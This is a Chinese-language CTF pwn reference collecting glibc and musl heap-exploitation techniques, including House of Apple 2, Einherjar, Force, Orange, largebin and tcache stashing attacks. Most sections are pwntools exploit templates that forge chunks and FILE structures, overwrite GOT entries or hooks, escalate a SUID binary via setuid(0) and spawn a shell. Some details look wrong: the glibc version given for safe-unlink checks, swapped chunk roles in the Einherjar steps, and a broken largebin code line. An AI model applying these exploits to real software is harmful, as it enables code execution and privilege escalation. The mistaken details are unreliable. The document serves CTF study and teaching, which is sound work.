# CTF Pwn - 堆利用技术

## 目录
- [House of Apple 2 — 面向 glibc 2.34+ 的 FSOP（0xFun 2026）](#house-of-apple-2--fsop-for-glibc-234-0xfun-2026)
  - [面向 SUID 二进制文件的 setcontext 变体（Midnight Flag 2026）](#setcontext-variant-for-suid-binaries-midnight-flag-2026)
- [House of Einherjar — 单字节空字节溢出（0xFun 2026）](#house-of-einherjar--off-by-one-null-byte-0xfun-2026)
- [堆利用](#heap-exploitation)
  - [通过应用操作进行堆布局整理（Codegate 2013）](#heap-grooming-via-application-operations-codegate-2013)
- [自定义分配器利用](#custom-allocator-exploitation)
  - [伪造 talloc 池头实现任意读/写（Boston Key Party 2016）](#talloc-pool-header-forgery-for-arbitrary-readwrite-boston-key-party-2016)
- [经典堆 Unlink 攻击（Crypto-Cat）](#classic-heap-unlink-attack-crypto-cat)
- [musl libc 堆利用 — Meta 指针 + atexit（UNbreakable 2026）](#musl-libc-heap-exploitation--meta-pointer--atexit-unbreakable-2026)
- [House of Orange](#house-of-orange)
- [House of Spirit](#house-of-spirit)
- [House of Lore](#house-of-lore)
- [House of Force（CSAW CTF 2016）](#house-of-force-csaw-ctf-2016)
- [tcache Stashing Unlink 攻击](#tcache-stashing-unlink-attack)
- [Unsafe Unlink 写入 BSS + Top Chunk 合并（SECCON 2016）](#unsafe-unlink-to-bss--top-chunk-consolidation-seccon-2016)
- [Largebin 攻击 — 专题技术（TravelGraph / Setjmp 2024）](#largebin-attack--dedicated-technique-travelgraph--setjmp-2024)
- [tcache 2.39 变更 — Key、Count 与 calloc](#tcache-239-changes--key-count-and-calloc)
- [House of Tangerine — tcache Count + Unsorted Bin 变体](#house-of-tangerine--tcache-count--unsorted-bin-variant)

关于 CTF 特有的 UAF、tcache 与自定义分配器利用变体——UAF 中的 vtable 指针编码、未初始化 chunk 残留数据泄漏、tcache strcpy 空字节溢出、相邻结构体函数指针溢出、隐藏菜单 tcache 投毒、tcache double-free 劫持 stdout、tcache 向 fastbin 的晋升、6 位 OOB 累加器、IS_MMAPED 位翻转、文件名正则 LSB fastbin，以及自定义分配器 unsafe unlink——见 [heap-techniques-2.md](heap-techniques-2.md)。

关于 FILE 结构（_IO_FILE）利用——fastbin 劫持 stdout vtable、_IO_buf_base 空字节覆写、glibc 2.24+ vtable 校验绕过、针对 stdin FILE 字段的 unsorted-bin 攻击、realloc-as-free UAF，以及引用计数回绕——见 [heap-fsop.md](heap-fsop.md)。

---

## House of Apple 2 — 面向 glibc 2.34+ 的 FSOP（0xFun 2026）

**适用场景：** 现代 glibc（2.34+）移除了 `__free_hook`/`__malloc_hook`。House of Apple 2 通过 `_IO_wfile_jumps` 使用 FSOP。

**完整利用链：** UAF → 泄漏 libc（unsorted bin 的 fd/bk）→ 泄漏堆地址（经 safe-linking 混淆的 NULL）→ 对 `_IO_list_all` 进行 tcache 投毒 → 伪造 FILE → exit 触发 shell。

**伪造 FILE 结构的要求：**
```python
fake_file = flat({
    0x00: b' sh\x00',           # _flags = " sh\x00" (fp starts with " sh")
    0x20: p64(0),                # _IO_write_base = 0
    0x28: p64(1),                # _IO_write_ptr = 1 (> _IO_write_base)
    0x88: p64(heap_addr),        # _lock (valid writable address)
    0xa0: p64(wide_data_addr),   # _wide_data pointer
    0xd8: p64(io_wfile_jumps),   # vtable = _IO_wfile_jumps
}, filler=b'\x00')

fake_wide_data = flat({
    0x18: p64(0),                # _IO_write_base = 0
    0x30: p64(0),                # _IO_buf_base = 0
    0xe0: p64(fake_wide_vtable), # _wide_vtable
})

fake_wide_vtable = flat({
    0x68: p64(libc.sym.system),  # __doallocate offset
})
```

**触发链：** `exit()` → `_IO_flush_all_lockp` → `_IO_wfile_overflow` → `_IO_wdoallocbuf` → `_IO_WDOALLOCATE(fp)` → `system(fp)`，其中 fp = `" sh\x00..."`。

**Safe-linking（glibc 2.32+）：** tcache 的 fd 指针经过混淆：`fd = ptr ^ (chunk_addr >> 12)`。要对 tcache 进行投毒：
```python
# When writing to freed chunk, mangle the target address:
mangled_fd = target_addr ^ (current_chunk_addr >> 12)
```

### 面向 SUID 二进制文件的 setcontext 变体（Midnight Flag 2026）

在利用 SUID-root 二进制文件时，`system("/bin/sh")` 会失败，因为当 `uid != euid` 时 dash 会丢弃权限。将 `system(fp)` 目标替换为 `setcontext(fp)`，以切换到先调用 `setuid(0)` 的 ROP 链：

```python
# Wide vtable targets setcontext instead of system
fake_wide_vtable = flat({
    0x68: p64(libc.sym.setcontext + 61),  # __doallocate → setcontext
})

# setcontext loads registers from the ucontext struct: __setcontext does
#   pushq %rdi / popq %rdx, so every load is relative to RDX in all
#   versions (2.28 and 2.39 alike) — RSP from [rdx+0xa0],
#   RIP from [rdx+0xa8], RDI (first argument) from [rdx+0x68].
#   (fp->_wide_data reaches setcontext as RDI via _IO_wdoallocbuf, but the
#   register loads inside __setcontext itself use RDX.)
# Place ROP chain at _wide_data structure:
fake_wide_data = flat({
    0x18: p64(0),                     # _IO_write_base = 0
    0x30: p64(0),                     # _IO_buf_base = 0
    0x68: p64(0),                     # RDI = 0 (for setuid(0))
    0xa0: p64(rop_chain_addr),        # RSP = pivot to ROP chain
    0xa8: p64(libc.sym.setuid),       # RIP = setuid as first call
    0xe0: p64(fake_wide_vtable_addr), # _wide_vtable
})

# ROP chain at rop_chain_addr:
rop = flat([
    pop_rdi_ret,
    libc.address + 0,               # After setuid(0) returns here
    # ... additional setup ...
    libc.sym.system,
    next(libc.search(b"/bin/sh\x00")),
])
```

**触发链：** `exit()` → `_IO_wfile_overflow` → `_IO_wdoallocbuf` → `setcontext(fp)` → 栈切换 → `setuid(0)` → `system("/bin/sh")`。

**关键要点：** `setcontext` 是通用的栈切换 gadget——它从受控内存中加载 RSP、RDI 和 RIP，从而能基于 FILE 利用实现任意 ROP 执行。对于 dash 强制要求 `uid == euid` 的 SUID 二进制文件来说必不可少。

---

## House of Einherjar — 单字节空字节溢出（0xFun 2026）

**漏洞：** 在 `malloc_usable_size` 末尾的单字节 NUL 溢出会清除下一 chunk 的 `PREV_INUSE`。

**利用链：**
1. 设置下一 chunk 的 `prev_size`，制造伪造的后向合并
2. 伪造 largebin 风格的 chunk，使 `fd/bk` 和 `fd_nextsize/bk_nextsize` 全部指向自身（以通过 `unlink_chunk()`）
3. 合并后，重叠的 chunk 可用于进行 tcache 投毒
4. 覆写 `stdout` 或 `_IO_list_all` 以实现 FSOP

**关键要求：** 自指向的 unlink 技巧是必须的。伪造 chunk 必须通过 `unlink_chunk()`，该检查验证 `FD->bk == P && BK->fd == P`，并且（对于大 chunk）验证 `fd_nextsize->bk_nextsize == P && bk_nextsize->fd_nextsize == P`：

```python
# Fake chunk layout (at known heap address fake_addr):
#   chunk header:
#     prev_size:      don't care
#     size:           target_size | PREV_INUSE  (must match consolidation math)
#     fd:             fake_addr   (self-referencing)
#     bk:             fake_addr   (self-referencing)
#     fd_nextsize:    fake_addr   (self-referencing, needed for large chunks)
#     bk_nextsize:    fake_addr   (self-referencing)

fake_chunk = flat({
    0x00: p64(0),                # prev_size
    0x08: p64(target_size | 1),  # size with PREV_INUSE set
    0x10: p64(fake_addr),        # fd -> self
    0x18: p64(fake_addr),        # bk -> self
    0x20: p64(fake_addr),        # fd_nextsize -> self
    0x28: p64(fake_addr),        # bk_nextsize -> self
}, filler=b'\x00')

# Victim chunk's prev_size must equal distance from fake_chunk to victim
# Off-by-one NUL clears victim's PREV_INUSE bit
# free(victim) triggers backward consolidation: merges with fake_chunk
# Result: consolidated chunk overlaps other live allocations
```

**布局步骤：**
1. 分配 chunk A（较大，用于存放伪造 chunk）、B（填充）、C（存在单字节溢出的受害者）
2. 将带自引用指针的伪造 chunk 写入 A
3. 对 C 触发单字节溢出，清除 B 的 PREV_INUSE 并设置 B 的 prev_size
4. free B → 向后合并到 A → 得到重叠 chunk
5. 在重叠区域上分配，以控制其他活跃 chunk

---

## 堆利用

- tcache 投毒（glibc 2.26+）
- fastbin dup / double free
- House of Force（旧版 glibc）
- Unsorted bin 攻击
- 检查 glibc 版本：`strings libc.so.6 | grep GLIBC`

**通过未初始化内存泄漏堆信息：**
- 输出用户数据的错误信息可能包含已释放 chunk 的元数据
- 已释放的 chunk 包含 libc 指针（unsorted bin 中的 fd/bk）
- sprintf/strcpy 缺少空字符终止会泄漏相邻内存
- 触发错误条件以泄漏 libc/堆基地址

**堆风水（Heap feng shui）：**
- 通过控制分配顺序/大小来安排堆布局
- 通过先分配再释放来制造特定大小的空洞
- 将目标结构放置在溢出源附近
- 使用带递增偏移的喷射模式（例如 0x200 步长）

### 通过应用操作进行堆布局整理（Codegate 2013）

**模式：** 通过多步应用层操作（在留言板、论坛或笔记应用中创建/回复/删除）获得可控的堆状态，以实施利用。

**技术：**
1. 创建 N 个条目，在 author/title/content 字段中放置溢出 payload
2. 为每个条目填满回复缓冲区（例如 127 条内容为 `"sh"` 的回复），将受控数据放置在可预测的堆位置
3. 有选择地删除条目，制造特定的堆空洞
4. 分配新条目使其落入已释放的 chunk，与仍然存活的数据重叠

```python
# Example: Codegate 2013 Vuln 400 — board-based heap grooming
# Step 1: Create 7 posts with overflow in content field
for i in range(7):
    create_post("YOLO", "YOLO",
        "A" * 36 + pack("I", got_addr) +    # Author overflow
        "A" * 604 + pack("I", got_addr) +    # Content overflow
        pack("I", plt_addr) * 80)            # Spray GOT targets

# Step 2: Fill reply buffers to heap-spray "sh" strings
for i in range(7):
    for j in range(127):
        reply_to_post(i, "sh")

# Step 3: Delete 5 of 7 to create specific heap holes
for i in [0, 1, 2, 3, 4]:
    delete_post(i)

# Step 4: Allocate 2 new entries into freed space
create_post(payload_a, payload_b, payload_c)
create_post(payload_d, payload_e, payload_f)

# Step 5: Trigger via modify + delete sequence
modify_post(target_id, trigger_payload)
delete_post(target_id)  # Triggers GOT overwrite → shell
```

**关键要点：** 应用操作（创建、回复、删除、修改）会映射为可预测大小的堆分配与释放。通过控制操作的顺序和次数，你可以达到与直接操纵堆相同的效果，只不过是通过应用自身的接口完成的。

## 自定义分配器利用

应用可能使用自定义分配器（nginx 内存池、Apache apr、游戏引擎）：

**nginx 内存池结构：**
- 内存池将分配链接起来，并带有析构回调
- `ngx_destroy_pool()` 遍历清理处理器
- 通过溢出覆写析构函数指针 + 参数
- 内存池释放时，调用 `system(controlled_string)`

**通用方法：**
1. 逆向分配器元数据布局
2. 在结构中查找析构/回调指针
3. 通过溢出破坏指针 + 第一个参数
4. 触发释放以调用受控函数

```python
# nginx pool exploit pattern
payload = flat({
    0x00: cmd * (0x800 // len(cmd)),      # Command string
    0x800: [libc.sym.system, HEAP + OFF] * 0x80,  # Destructor spray
    0x1010: [0x1020, 0x1011],              # Pool metadata
    0x1010+0x50: [HEAP + OFF + 0x800]      # Cleanup handler ptr
}, length=0x1200)
```

### 伪造 talloc 池头实现任意读/写（Boston Key Party 2016）

**模式：** talloc 是一种分层内存分配器（用于 Samba、CUPS 等）。伪造带可控字段的假池头，将分配重定向到任意地址。

```c
// talloc pool header fields: end, object_count, hdr_fill
// followed by talloc_chunk: next, prev, parent, child, refs, name, size, flags, pool
// Set pool boundaries to span target address
// Next allocation returns attacker-controlled address
// Read GOT for libc leak, write __free_hook with system()
```

**利用步骤：**
1. 通过应用数据泄漏堆地址
2. 伪造 talloc 池头，使 `end` 指向目标地址之后
3. 下一次 `talloc()` 调用返回位于攻击者所选位置的内存
4. 利用任意读（GOT）泄漏 libc，利用任意写覆写 hook

**关键要点：** 自定义分配器的池元数据控制未来分配落在何处。当应用使用 talloc 时，伪造池头可提供任意内存位置分配。其分层父子结构意味着破坏一个头部会级联影响整个分配树。

**参考：** Boston Key Party 2016

## 经典堆 Unlink 攻击（Crypto-Cat）

**适用场景：** 旧版 glibc（< 2.26，无 tcache）或教学性质的堆题。溢出某个堆 chunk 的元数据，破坏下一个 chunk 的 `prev_size` 和 `size` 字段，然后在 `free()` 期间触发 unlink，将任意值写到任意地址。

**dlmalloc unlink 的工作原理：**
```c
// When free() consolidates with an adjacent free chunk:
// FD = P->fd, BK = P->bk
// FD->bk = BK    (write BK to FD + offset)
// BK->fd = FD    (write FD to BK + offset)
// This is a write-what-where primitive
```

**利用模式：**
1. 分配两个相邻的 chunk（A 和 B）
2. 将 A 的数据溢出写入 B 的 chunk 头：
   - 将 B 的 `prev_size` 设为 A 的数据大小（伪造“前一个 chunk 空闲”）
   - 清除 B 的 `PREV_INUSE` 位（位于 `size` 字段中）
   - 在 A 的数据区域中构造伪造的 `fd` 和 `bk` 指针
3. free B → `free()` 认为 A 也是空闲的，触发后向合并 → 对伪造 chunk 执行 unlink

```python
from pwn import *

# Fake chunk in A's data region
fake_fd = target_addr - 0x18  # GOT entry - 3*sizeof(ptr)
fake_bk = target_addr - 0x10  # GOT entry - 2*sizeof(ptr)

# Overflow from A into B's header
payload = p64(0)              # fake prev_size for A
payload += p64(data_size)     # fake size for A (marks A as "free")
payload += p64(fake_fd)       # fd pointer
payload += p64(fake_bk)       # bk pointer
payload += b'A' * (data_size - 32)  # fill A's data
payload += p64(data_size)     # overwrite B's prev_size
payload += p64(b_size & ~1)   # overwrite B's size, clear PREV_INUSE bit

# After free(B): target_addr now contains a pointer we control
```

**现代缓解措施：** glibc 2.26+ 增加了安全 unlink 检查（`FD->bk == P && BK->fd == P`）。对于现代堆，请改用 tcache 投毒、House of Apple 2 或 House of Einherjar。

**关键要点：** unlink 宏执行两次指针写入。通过控制伪造 chunk 中的 `fd` 和 `bk`，你能得到一个受约束的写任意值到任意地址原语：每个位置被写入另一个位置的值。经典用法：用 win 函数或 shellcode 的地址覆写 GOT 表项。

---

## musl libc 堆利用 — Meta 指针 + atexit（UNbreakable 2026）

**模式（atypical-heap）：** 二进制链接的是 musl libc（而非 glibc）。musl 的分配器使用 `meta` 结构而不是 chunk 头。OOB 读取泄漏 `meta->mem` 指针；任意写将分配重定向到受控地址。

**musl 分配器布局：**
- 每个分配属于一个 `group`，由 `meta` 结构管理
- `meta->mem` 指向该 group 的数据区域
- 首个 `0x70` 大小的分配会将 `meta0->mem` 放在距 PIE 基址固定偏移处（例如 `chall_base + 0x3f20`）

**利用链：**
1. **泄漏 meta 指针** — 从堆分配偏移 `0x80` 处进行 OOB 读取，读出 `meta` 结构指针
2. **恢复 PIE 基址** — `meta0->mem` 位于距二进制基址固定偏移处
3. **重定向分配** — 覆写 `meta->mem`，使其指向一个存活的 group 或目标地址。随后从该 group 的分配会返回攻击者控制的内存
4. **劫持 atexit** — 将 musl 的 `atexit` 处理器链表覆写为 `system("cat flag")`。程序正常退出时即触发代码执行

```python
# Leak meta pointer via OOB read
meta_ptr = leak_at_offset(0x80)
pie_base = meta_ptr - 0x3f20  # fixed offset for first 0x70 allocation

# Rewrite meta->mem to redirect future allocations
write_at(meta_ptr + META_MEM_OFFSET, target_addr)

# Next alloc returns target_addr — use to overwrite atexit handlers
alloc_and_write(atexit_list_addr, system_addr, "cat flag")
```

**关键要点：** musl 的分配器元数据（`meta` 结构）与堆数据分开存放，但可预测的偏移将其与二进制基址关联起来。与 glibc 不同，musl 没有 safe-linking 或 tcache——破坏 `meta->mem` 即可直接控制分配。`atexit` 处理器链表是比 glibc 的 `__free_hook`（在 2.34+ 已移除）更简单的代码执行目标。

**检测：** 二进制使用 musl libc（检查 `ldd`，或 `strings binary | grep musl`）。常见于带读/写原语的菜单式堆题。

---

## House of Orange

**模式：** 在不调用 `free()` 的情况下触发 unsorted bin 分配。通过堆溢出将 top chunk 的 size 覆写为较小值。下一次大分配无法使用 top chunk，迫使 `sysmalloc` 将旧的 top chunk 释放进 unsorted bin。然后破坏已释放的 chunk 以进行 FSOP 或 tcache 攻击。

```python
# Step 1: Overflow to corrupt top chunk size
# Top chunk must have PREV_INUSE set and size aligned to page
# Size must be < MINSIZE away from page boundary
edit(0, b'A' * overflow_len + p64(0xc01))  # Fake small top chunk

# Step 2: Request larger than corrupted top size
# Forces sysmalloc → old top freed into unsorted bin
add(0x1000, b'B')  # Triggers the free

# Step 3: Unsorted bin attack or FSOP from here
# Overwrite _IO_list_all via unsorted bin's bk pointer
```

**关键要点：** House of Orange 无需调用 `free()` 就能创建一个空闲 chunk——当二进制没有删除/释放功能时至关重要。被破坏的 top chunk size 必须满足：`(size & 0xFFF) == 0`（页对齐末尾）、`size >= MINSIZE`，且 `PREV_INUSE` 位已置位。

**要求：** 能够触及 top chunk 元数据的堆溢出。经典变体适用于 glibc < 2.26；现代版本需要 FSOP 链（House of Apple 2）。

---

## House of Spirit

**模式：** 在攻击者控制的内存（栈、.bss 或堆）中伪造 chunk，然后对其 `free()` 使其进入 bin。下一次该大小的分配会返回这个伪造 chunk，从而获得对目标区域的写权限。

```python
# Forge fake fastbin chunk on the stack
# Need valid size field and next chunk's size for validation
fake_chunk = flat(
    0,              # prev_size
    0x41,           # size (0x40 + PREV_INUSE) — must match target fastbin
    0, 0, 0, 0, 0, 0,  # data area (8 qwords for 0x40 chunk)
    0,              # next chunk prev_size
    0x41,           # next chunk size (passes free() validation)
)

# Write fake chunk address somewhere the binary will free()
# e.g., overwrite a pointer that gets passed to free()
overwrite_ptr(target_ptr, addr_of_fake_chunk + 0x10)

# Trigger free(target_ptr) → fake chunk enters fastbin
trigger_free()

# Next malloc(0x38) returns our fake chunk → write to controlled area
malloc_and_write(0x38, payload)
```

**关键要点：** 关键约束在于 `free()` 会校验 chunk 的 size 以及“下一个” chunk（位于 `chunk + size`）的 size。两者都必须看起来合法——大小在 fastbin 范围内（64 位下为 0x20-0x80），且对齐与标志位正确。

---

## House of Lore

**模式：** 破坏 smallbin chunk 的 `bk` 指针，使其指向攻击者控制内存中的伪造 chunk。当从该 smallbin 进行分配时，伪造 chunk 会被链入 bin。第二次分配会返回该伪造 chunk，从而获得任意写。

```python
# Step 1: Free a chunk into smallbin (via unsorted bin → sorted)
free(chunk_a)
malloc(large_size)  # Forces sorting: chunk_a moves to smallbin

# Step 2: Forge fake chunk in target area
# fake->fd must point back to the real smallbin chunk
# fake->bk must point to another valid-looking chunk (or same)
fake = flat(
    0, 0x91,                    # prev_size, size
    addr_of_real_chunk,         # fd → points back to legitimate chunk
    addr_of_fake2,              # bk → another fake or self
)

# Step 3: Overwrite chunk_a->bk to point to our fake chunk
edit_freed_chunk(chunk_a, bk=addr_of_fake)

# Step 4: Two allocations from this smallbin
alloc1 = malloc(0x80)  # Returns chunk_a (legitimate)
alloc2 = malloc(0x80)  # Returns our fake chunk → arbitrary write!
```

**关键要点：** 需要破坏已释放 smallbin chunk 的 `bk`。伪造 chunk 的 `fd` 必须指回一个其 `bk` 指向该伪造 chunk 的 chunk——glibc 会检查 `victim->bk->fd == victim`。在旧版 glibc 中此检查较弱。

---

## House of Force（CSAW CTF 2016）

**模式：** 用一个大值（例如 `0xffffffffffffffff`）覆写 wilderness（top）chunk 的 size 字段，然后请求一个精心计算的分配，将堆指针移动到任意地址（例如 GOT 表）。

```python
from pwn import *

elf = ELF('./target')
libc = ELF('./libc.so.6')

# Step 1: Overflow into top chunk header, set size to -1 (0xffffffffffffffff)
add_card(-1, b'A' * 24 + p64(0xffffffffffffffff))

# Step 2: Calculate distance from top chunk to target (e.g., GOT entry)
# evil_size = target_address - current_top_chunk_ptr - metadata_size
target = elf.got['strtol']
evil_size = target - 16 - top_chunk_ptr

# Step 3: Allocate evil_size to advance top chunk pointer to target
add_card(evil_size - 25, b'')

# Step 4: Next allocation overlaps the target - write desired value
# Overwrite strtol@GOT with system() address
add_card(100, p64(libc.symbols['system']))

# Step 5: Trigger - next call to strtol(user_input) calls system(user_input)
io.sendline(b'/bin/sh')
```

**关键要点：** House of Force 需要：(1) 溢出进入 top chunk 以控制其 size 字段；(2) 一次由攻击者控制大小的 malloc 来定位堆；(3) 随后在目标地址处分配。适用于 glibc < 2.29，该版本之后加入了 top chunk 大小校验。

---

## tcache Stashing Unlink 攻击

**模式：** 利用 `malloc()` 期间 tcache 与 smallbin 的交互。当某个大小的 tcache 未满时，从 smallbin 的 `malloc()` 会将剩余 smallbin chunk “stash”到 tcache 中。在 stash 过程中，会直接沿 `bk` 指针遍历而不做完整校验，从而允许把任意地址链入 tcache。

```python
# Setup: Need 7 chunks in tcache (to later drain) + 2 in smallbin
# The 2nd smallbin chunk has corrupted bk → target address

# Step 1: Fill tcache with 7 chunks, then free 2 more into smallbin
for i in range(7):
    free(tcache_chunks[i])
# These two go to unsorted → smallbin after sorting
free(smallbin_chunk_1)
free(smallbin_chunk_2)
malloc(large)  # Sort unsorted bin → chunks enter smallbin

# Step 2: Drain tcache
for i in range(7):
    malloc(target_size)

# Step 3: Corrupt smallbin_chunk_2->bk to point to (target_addr - 0x10)
# target_addr - 0x10 because tcache stores user data pointer at chunk+0x10
edit_after_free(smallbin_chunk_2, bk=target_addr - 0x10)

# Step 4: Allocate from smallbin
# malloc returns smallbin_chunk_1
# Stashing mechanism follows bk chain:
#   smallbin_chunk_2 gets stashed into tcache
#   Then follows corrupted bk → target gets stashed into tcache too!
malloc(target_size)

# Step 5: Next two mallocs: first returns smallbin_chunk_2, second returns target
malloc(target_size)  # Returns chunk_2
malloc(target_size)  # Returns target_addr → arbitrary write!
```

**关键要点：** 在 stash 过程中，glibc 会设置 `bck->fd = bin`（其中 `bck = victim->bk`），实际上向 `target_addr` 写入了一个 main_arena 指针。这是一个强大的写任意值到任意地址原语。写入值是堆/libc 地址（不完全受控），但足以破坏 FILE 结构、tcache 元数据或其他堆状态。

**要求：** glibc 2.29+（tcache 与 smallbin 的交互）。能够破坏已释放 smallbin chunk 的 `bk` 指针。

---

## Unsafe Unlink 写 BSS + Top Chunk 合并（SECCON 2016）

**模式：** 在经典 unsafe unlink 将一个自引用指针写入 BSS 的 note 表之后，在 BSS 中构造第二个伪造 chunk，使其 size 覆盖从 BSS 地址到堆 top chunk 的范围：`size = (heap_top_addr - bss_fake_addr) | PREV_INUSE`。释放这个伪造 chunk 会使其与 top chunk 合并，实际上把堆的分配基址迁移到了 BSS。后续 malloc 调用返回的内存与全局指针表重叠，从而获得任意读/写。

```python
# Step 1: Unsafe unlink places self-pointer at bss_table[3]
# Fake chunk: fd = &bss_table[3] - 0x18, bk = &bss_table[3] - 0x10
add_memo(248, p64(0) + p64(0) + p64(bss_table + 0x100 + 8 - 24) +
         p64(bss_table + 0x100 + 8 - 16) + b'A' * 208 + p64(prev_size))

# Step 2: Fake BSS chunk with size spanning to top chunk
fake_size = heap_base + 0x310 - bss_addr + 0x1  # | PREV_INUSE
edit_memo(3, b'A' * (256-32) + p64(prev_size) + p64(fake_size) + b'A' * 15)
delete_memo(1)  # consolidation moves top chunk to BSS

# Step 3: malloc now returns BSS memory — overwrite global pointers
add_memo(size, p64(environ_addr))  # write &environ into note slot
# read_memo leaks stack address from environ
```

**关键要点：** 标准 unsafe unlink 只提供单次写原语。此变体通过把 top chunk 合并武器化，将其扩展为完整的任意读/写：任何后续 `malloc` 都返回与 BSS 重叠的内存，把一次写入变成在全局数据段内无限制的受控分配。

## Largebin 攻击 — 专题技术（TravelGraph / Setjmp 2024）

**适用场景：** glibc 2.30+，具备可破坏 largebin chunk 的 `bk`、`bk_nextsize` 或 `fd_nextsize` 的堆溢出 / UAF。相关变体在 *TravelGraph (2024)* 与 *Setjmp (2024)* 中被滥用，当时 tcache 已满/被隔离，只能走到 unsorted/largebin 路径。

**背景 — largebin 结构：**
```c
// glibc malloc/malloc.c — malloc_chunk for large sizes (0x400+)
struct malloc_chunk {
    size_t      prev_size;
    size_t      size;             // | PREV_INUSE | IS_MMAPPED | NON_MAIN_ARENA
    struct malloc_chunk *fd;      // largebin doubly-linked list (insertion order)
    struct malloc_chunk *bk;
    struct malloc_chunk *fd_nextsize; // sorted by size (descending)
    struct malloc_chunk *bk_nextsize;
};
// Each largebin index holds chunks of a size range, sorted largest→smallest via fd_nextsize.
```

**largebin 的安全 unlink 检查（glibc ≥ 2.30）：**
```c
// _int_free / unlink_chunk validation — large chunks must pass both:
if (chunksize(P) != prev_size(next_chunk(P))) abort();
if (FD->bk != P || BK->fd != P) abort();                          // fd/bk check
if (FD_nextsize->bk_nextsize != P || BK_nextsize->fd_nextsize != P) abort(); // nextsize check
```

**bk_nextsize 攻击原语：**

在将一个新的 large chunk `victim` 插入 largebin 且 `victim->size` 不是最大时：

```c
// malloc.c — insertion into largebin (simplified):
if ((unsigned long)(size) < (unsigned long)chunksize_nomask(bck->bk_nextsize->...))) {
    fwd = bck;
    bck = bck->bk_nextsize;
    fwd->bk_nextsize = bck->bk_nextsize; // arbitrary write if bck->bk_nextsize corrupted
}
```

若攻击者将已释放 largebin chunk 的 `bk_nextsize` 破坏为 `target - 0x20`，则赋值 `fwd->bk_nextsize = victim` 会将 `victim`（堆地址）写入 `*(target)`。通过第二次插入，攻击者还可以破坏 `bk`，将 `main_arena` 地址写入 `target`。

**经典 Largebin 攻击步骤（含安全 unlink 绕过）：**

```python
from pwn import *

# 1. Allocate 2 large chunks (>0x400) that land in same largebin range
#    and a guard chunk to prevent consolidation.
a = malloc(0x428)  # A  -> will be freed to unsorted → largebin
b = malloc(0x428)  # B  -> second largebin chunk (size differs by 0x10 to trigger branch)
guard = malloc(0x28)

# 2. Free A to unsorted, then trigger sort into largebin via large allocation
free(a)
malloc(0x500)  # forces unsorted → largebin sorting; A now in largebin

# 3. Forge fake chunk that passes safe-unlink inside A (self-pointing)
#    Required for any later unlink/consolidation — otherwise free(B) aborts.
fake = flat({
    0x00: p64(0),
    0x08: p64(0x430 | 1),
    0x10: p64(a_addr),       # fd -> self
    0x18: p64(a_addr),       # bk -> self
    0x20: p64(a_addr),       # fd_nextsize -> self
    0x28: p64(a_addr),       # bk_nextsize -> self
})
edit(a, fake)  # overflow/UAF writes fake metadata into freed A

# 4. Corrupt B's bk_nextsize while B is still allocated or freed but not yet sorted
#    Goal: next largebin insertion writes heap addr to target (e.g., __free_hook, global array)
target = free_hook - 0x20  # bk_nextsize write is at offset 0x28 → target-0x20
edit(b, p64(0)*3 + p64(target))  # overwrite bk_nextsize field at +0x28

# 5. Free B → unsorted → next malloc sorts both A and B into largebin
#    Insertion path follows corrupted bk_nextsize → writes heap addr to target
free(b)
malloc(0x500)  # triggers largebin insertion → arbitrary heap write to target

# 6. Follow-up: overwrite target with system / stack pivot
#    Second variant: corrupt bk (fd/bk path) to write libc main_arena to target+8
```

**关键要求：**
- 同一 bin 索引中至少需要 2 个 size 不同的 large chunk（以便进入 `size < bck->bk_nextsize->size` 分支）。
- 需要溢出/UAF 在排序前覆写 `fd/bk/fd_nextsize/bk_nextsize`。
- 安全 unlink 绕过：伪造 chunk 的四个指针全部指向自身（自引用）。除非触发合并，真实利用其实并不需要通过与 unlink 相关的检查——纯粹的 largebin 插入只需要破坏 `bk_nextsize`，但任何触发合并的 `free()` 都必须通过完整检查。
- glibc 2.32+ 为 tcache 增加了 `safe-linking`，但未对 largebin 的 `bk_nextsize` 增加——largebin 的 nextsize 指针仍是原始值，使得该原语在 2024 年的题目中依然可用。

**TravelGraph / Setjmp (2024) 要点：**
- 两道题都隔离了 tcache（计数耗尽或走 `calloc` 路径），迫使走 unsorted/largebin 路径。
- TravelGraph 使用了一个 `Graph` 对象，其 `size` 字段紧邻堆 chunk 元数据——溢出 `size` 使 chunk 看起来很大，随后 largebin 插入覆写了一个函数指针表。
- Setjmp 以 `jmp_buf` 为目标：覆写 `__jmpbuf[6]`（保存的 RSP），借助 largebin 的 `bk_nextsize` 写入，在下一次 `longjmp` 时获得 RIP 控制。

**缓解措施与检测：**
- glibc 2.38 收紧了 `largebin` 插入：如果 `bk_nextsize->fd_nextsize != bck` 则提前中止。绕过要求伪造的 `bk_nextsize` 链构成有效的循环链表（自指向即可满足）。
- 始终先检查 tcache 计数——如果 tcache bin 未满（2.39 下 count < 7），`free()` 会进入 tcache 而非 unsorted/largebin。排空 tcache 或使用 `calloc` 大小的分配来绕过（见 tcache 2.39 说明）。

---

## tcache 2.39 变更 — Key、Count 与 calloc

**glibc 2.39 tcache 布局（x86-64）：**

```c
typedef struct tcache_entry {
    struct tcache_entry *next;  // +0x00: safe-linked (mangled)
    uintptr_t            key;   // +0x08: random tcache key (double-free detection)
} tcache_entry;

typedef struct tcache_perthread_struct {
    uint16_t      counts[TCACHE_MAX_BINS];  // +0x00: per-bin counts, 64 x 2 bytes = 0x80 bytes
    tcache_entry *entries[TCACHE_MAX_BINS]; // +0x80: heads (mangled next)
} tcache_perthread_struct;
// On 2.39, TCACHE_MAX_BINS=64, max count per bin = 7 (7 since 2.29, unchanged in 2.39)
```

**2.39 实际行为（malloc/malloc.c，tag glibc-2.39）：**
- `key` 位于 `+0x08`，该设计始于 2.32，而非 2.39。double-free 检测会比较 `e->key == tcache_key`（位于 `_int_free`，malloc.c:4527），并在中止前遍历 bin 链表进行确认。`tcache_key` 是一个进程级的 `static uintptr_t`（malloc.c:3127-3128），在 `tcache_key_initialize`（malloc.c:3140-3152）中从 getrandom 初始化一次——它不是每个线程独立的，也不保存在 `tcache_perthread_struct` 中，因此所有线程共享同一个 key 值。
- `counts[]` 是 `uint16_t counts[TCACHE_MAX_BINS]`（malloc.c:3120）：64 项 x 2 字节 = 128 字节，因此 `entries[]` 起始于 +0x80，而不是 +0x40。最大计数被强制为 7——释放第 8 个同大小 chunk 会进入 fastbin/unsorted，而非 tcache。**在 glibc 2.39 Ubuntu 24.04 上 Count = 7 是硬性上限。**
